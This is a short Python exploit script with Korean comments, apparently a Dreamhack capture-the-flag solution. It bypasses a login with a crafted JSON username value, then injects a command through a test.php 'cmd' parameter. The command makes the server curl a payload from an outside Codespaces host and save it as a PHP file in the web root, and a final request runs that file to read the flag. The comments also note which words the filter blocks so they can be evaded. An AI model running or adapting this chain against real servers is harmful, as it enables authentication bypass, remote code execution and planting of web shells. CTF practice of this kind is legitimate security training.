import requests

TARGET = "http://localhost:8080"                    # 드림핵 문제 서버 (proxy.sh 중계)

# [준비] Codespaces 파일 보관함 주소 (8000 포트, Public)
# 드림핵 서버가 이 주소로 txt 파일을 가지러 옴 → localhost 말고 Public 주소!
FILE_URL = "https://turbo-eureka-v6v59g9p7wx739p6-8000.app.github.dev/exploit.txt"

# [저장 이름] 드림핵 서버에 저장될 PHP 파일 이름 (막힌 단어 flag, sh, bin 넣지 않기)
SAVE_NAME = "exploit.php"

s = requests.Session()

# 1. admin 세션 받기
res = s.post(TARGET + '/index.php', data={"username": '{"username": true}'})
print(res.status_code)

# 2. test.php에 cmd 보내기
#    - curl로 내 보관함의 txt 파일을 받아서 /var/www/html/ 에 PHP 이름으로 저장하라는 명령
#    - 결과는 화면에 안 나오는 게 정상
res = s.get(TARGET + '/test.php', params={'cmd': f'curl {FILE_URL} -o /var/www/html/{SAVE_NAME}'})
print(res.status_code)

# 3. 저장한 PHP 파일 주소로 요청 보내기
#    - 서버가 PHP를 실행해서 /flag 결과를 돌려줌
#    - 받은 화면 출력해서 flag 확인
res = s.get(TARGET + f'/{SAVE_NAME}')
print(res.status_code)
print(repr(res.text))